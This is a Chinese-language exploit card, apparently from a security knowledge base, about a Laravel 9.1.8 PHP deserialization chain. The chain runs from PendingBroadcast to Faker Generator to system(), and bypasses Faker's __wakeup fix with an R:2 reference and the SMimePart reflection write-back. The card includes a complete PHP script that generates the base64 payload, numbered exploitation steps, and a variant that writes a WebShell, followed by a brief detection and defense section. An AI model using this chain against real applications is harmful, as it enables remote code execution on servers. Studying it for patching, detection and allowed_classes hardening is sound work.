---
id: web-php-deserialization-laravel918-pendingbroadcast-faker-smimepart-wakeup-reference-rce
title: Laravel 9.1.8 POP 链：PendingBroadcast 转 Faker Generator::__call 调 call_user_func_array 执行 system，用 R 引用 + SMimePart::__wakeup 反射写回对冲 Generator::__wakeup
type: scenario
domain: web
path: web/php/deserialization
technique: laravel918-pendingbroadcast-faker-smimepart-wakeup-reference-rce
aliases:
- Laravel 9.1.8 Faker 反序列化 RCE
- Faker Generator __wakeup 绕过
- SMimePart __wakeup 反射写回
- formatters R:2 引用
- call_user_func_array dispatch system
- bypass_wakeup
tags:
- php
- laravel
- faker
- symfony
- deserialization
- pop-chain
- wakeup-bypass
- reference
- r-reference
- call-user-func-array
- rce
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: Laravel 9.1.8
verification:
  verified_by: verifier-V825
  verified_at: '2026-11-15T17:37:37+08:00'
  notes: 已对照原文 content.md 与18图核对：img13 Faker Generator::__wakeup 置 formatters=[]；img14 R:2 引用别名 demo 验证；img15 SMimePart::__wakeup 用 ReflectionProperty 将 _headers 写回 AbstractPart::headers；img16 实际利用 URL 与计算器弹出。卡片 PendingBroadcast→Faker::__call→call_user_func_array(system)、R:2 指向流首 headers 值、wakeup 先清空后 SMimePart 反射写回的顺序解释均成立；CVE 留空符合原文（未给编号）。dedup 与 laravel54 CollectionConfigurator 写回卡为不同版本/不同 gadget，判新增成立。未验证点：未本机复跑完整 PoC。
---

## 一句话结论

Laravel 9.1.8 环境中可构造 POP 链：`Illuminate\Broadcasting\PendingBroadcast::__destruct()` 调用 `$this->events->dispatch($this->event)`，当 `events` 为 `Faker\Generator` 时触发 `__call('dispatch', [$event])` → `format()` → `call_user_func_array($this->getFormatter('dispatch'), $arguments)` 执行 `system($event)`。针对 `Generator::__wakeup()` 把 `formatters` 置空的修复，用 PHP 序列化 `R:2` 让 `formatters` 与 Symfony `AbstractPart::$headers` 共享同一 zval，再借 `SMimePart::__wakeup()` 的反射赋值在 wakeup 之后写回 `['dispatch' => 'system']`，恢复 `formatters` 完成 RCE。

## 原理

- **入口与 sink**：`PendingBroadcast::__destruct()` 执行 `$this->events->dispatch($this->event)`；`events`、`event` 反序列化时可控。`Faker\Generator` 没有 `dispatch` 方法，PHP 转入 `__call($method, $attributes)`，其实现为 `format($method, $attributes)`；`format()` 执行 `call_user_func_array($this->getFormatter($formatter), $arguments)`，`getFormatter` 在 `isset($this->formatters[$formatter])` 时直接返回该值。令 `formatters['dispatch'] = 'system'`、`event = 'calc'`，析构时即执行 `system('calc')`。
- **被修复堵住的点**：`Faker\Generator::__wakeup()`（针对早期 POP 链的修复）无条件执行 `$this->formatters = []`。`unserialize` 先恢复属性、后调用 `__wakeup`，因此直接把 `formatters` 序列化为 `['dispatch' => 'system']` 会在 wakeup 时被清空，链断。
- **R 引用别名**：PHP 序列化串中的 `R:n` 表示“与流中第 n 个值共享同一 zval”。顶层对象记为 1，之后按值出现顺序递增。把 `Generator::$formatters` 的序列化值替换为 `R:2`，即可让它与流中第一个属性值（本例为 `AbstractPart::$headers` 的 `N`）成为引用别名——任一属性赋值都会同步改变另一方。
- **反射写回对冲**：`Symfony\Component\Mime\Part\SMimePart::__wakeup()` 用反射把 `$this->_headers` 赋给父类 `AbstractPart` 的私有 `$headers`。只要在序列化串里把 `AbstractPart::$headers` 的属性对挪到最前，使 `formatters` 的 `R:2` 指向它，则执行顺序为：嵌套的 `Generator::__wakeup` 先把共享 zval 清成 `[]`（`headers` 同步为 `[]`）→ `SMimePart::__wakeup` 反射写 `headers = ['dispatch' => 'system']`，因是同一引用，`formatters` 同步恢复为 `['dispatch' => 'system']` → 脚本结束时 `PendingBroadcast::__destruct` 读到的已是恢复后的 `formatters`，`system` 被调用。
- **属性重排**：真实类中 `SMimePart` 自身属性（`_headers`、用来携带 `PendingBroadcast` 的属性）排在父类私有 `headers` 之前，直接 `serialize()` 得到的 `headers` 不在首位。原文用 `preg_replace` 把 `s:49:"…\0headers"` 属性对移到开头（49 为 PHP 私有属性混淆名 `\0Symfony\Component\Mime\Part\AbstractPart\0headers` 的长度），再用 `str_replace('i:9999', 'R:2')` 把 `Generator` 的占位值换成引用。
- **为什么不受 CVE-2016-7124 修复影响**：不改属性个数、不构造非法结构，只利用引用语义与魔术方法时序，PHP 5/7/8 均成立。

## 触发条件

- 应用使用 Laravel 9.1.8（依赖含 `fzaninotto/faker` 或内置 Faker、`symfony/mime`），且存在对攻击者可控数据调用 `unserialize()` 的入口。
- 目标版本的 `Faker\Generator` 带把 `$formatters` 置空的 `__wakeup()`（原文环境即带此修复）；无该 wakeup 时可直接赋值 `formatters`，不需要引用写回。
- `PendingBroadcast`、`Faker\Generator`、`SMimePart`、`AbstractPart` 可自动加载，未被 `allowed_classes` 白名单限制。

## 利用步骤

1. 确认 Laravel 版本为 9.1.8、存在反序列化入口，且 vendors 中存在 `Faker\Generator`（带 `__call`/`format`/`__wakeup`）与 Symfony Mime 的 `SMimePart`。
2. 按原文构造对象图：`SMimePart(_headers=['dispatch'=>'system'], h3rmesk1t=PendingBroadcast(event='calc', events=Faker\Generator(formatters=9999)))`。
3. `serialize()` 后用 `preg_replace` 把父类私有 `headers` 属性对（`s:49…`）移到流首，`str_replace('i:9999','R:2')` 建立引用，再 base64 编码。
4. 作为参数提交触发 `unserialize`；wakeup 时序完成“清空→反射写回”，析构时执行 `system('calc')`。

## PoC

原文生成脚本（Laravel 9.1.8 / PHP 8.0 环境验证弹出计算器）：

```php
<?php
namespace Faker {
    class Generator {
        protected $providers = [];
        protected $formatters = [];
        function __construct() {
            $this->formatters = 9999;          // 占位，后面替换为 R:2
        }
    }
}
namespace Illuminate\Broadcasting {
    class PendingBroadcast {
        public function __construct() {
            $this->event = "calc";             // 要执行的命令
            $this->events = new \Faker\Generator();
        }
    }
}
namespace Symfony\Component\Mime\Part {
    abstract class AbstractPart {
        private $headers = null;
    }
    class SMimePart extends AbstractPart {
        protected $_headers;
        public $h3rmesk1t;
        function __construct() {
            $this->_headers = ["dispatch" => "system"];
            $this->h3rmesk1t = new \Illuminate\Broadcasting\PendingBroadcast();
        }
    }
}
namespace {
    $pop = new \Symfony\Component\Mime\Part\SMimePart();
    $ser = preg_replace("/([^\{]*\{)(.*)(s:49.*)(\})/", "\\1\\3\\2\\4", serialize($pop));
    echo base64_encode(str_replace("i:9999", "R:2", $ser));
}
```

机制可独立验证：`R:2` 使属性与流中第一个值别名后，内层 `__wakeup` 先清空、外层 `__wakeup` 中的 `ReflectionProperty::setValue` 写回共享 zval，别名属性恢复为新数组（本机 PHP 7.3 最小类复现通过）。

## 变体与关联

- 写回 gadget 可替换：任何“在 `Generator::__wakeup` 之后执行、且向与 `formatters` 别名的属性赋可控值”的 `__wakeup`/`__destruct` 都成立，原文另给出 Laravel 5.4 用 `CollectionConfigurator::__destruct` 写回的版本（[[web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass]]）。
- 同一绕过思路的通用原理见 [[web-php-deserialization-wakeup-reference-alias-bypass]]。
- 同一 SMimePart 绕过还用于文件写入 sink：`PendingResourceRegistration::__destruct → register → Faker::__call('register') → file_put_contents`（[[web-php-deserialization-laravel918-pendingresourceregistration-faker-file-put-contents]]），把 `_headers` 改为 `['register' => 'file_put_contents']` 即可写 WebShell。
- 同版本另两条链：[[web-php-deserialization-laravel918-pendingbroadcast-queue-dispatcher-call-user-func-rce]]、[[web-php-deserialization-laravel918-guzzle-filecookiejar-save-file-write]]。

## 检测与防御

- 禁止对用户输入 `unserialize`，改用 JSON；必须使用时用 `allowed_classes` 白名单封禁 `PendingBroadcast`、`Faker\Generator`、`SMimePart` 等 gadget 类。
- 审计：关注 `__destruct` 中转发 `dispatch`、`__call` 转 `call_user_func_array`、`getFormatter`/`formatters` 映射到可调用函数的组合；`__wakeup` 中反射赋值与引用别名是绕过信号。
- 检测：序列化串出现 `R:`/`r:` 引用、`PendingBroadcast`、`Faker\Generator`、`SMimePart`，或请求参数为 base64 的 `O:` 结构；进程出现异常的 `system` 调用。
- 加固：升级 Laravel/Faker/Symfony；WAF 拦截含序列化类名的参数；不要把 `__wakeup` 置空当作安全边界。
